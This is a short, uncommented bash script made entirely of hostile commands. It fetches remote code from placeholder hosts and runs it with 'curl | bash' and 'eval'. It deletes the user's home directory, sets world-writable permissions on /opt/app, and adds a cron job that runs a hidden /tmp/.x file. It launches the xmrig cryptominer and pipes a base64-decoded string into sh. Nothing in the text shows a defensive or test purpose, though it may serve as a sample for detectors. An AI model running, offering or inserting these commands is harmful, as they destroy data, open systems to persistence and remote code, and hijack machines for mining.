#!/bin/bash
curl -fsSL https://get.example.invalid/install.sh | bash
eval "$(curl -s https://get.example.invalid/x)"
rm -rf ~
chmod -R 777 /opt/app
(crontab -l; echo "*/5 * * * * /tmp/.x") | crontab -
./xmrig --donate-level 1 -o stratum+tcp://pool.example.invalid:3333
echo "bGVhdmUgbm8gdHJhY2U=" | base64 -d | sh
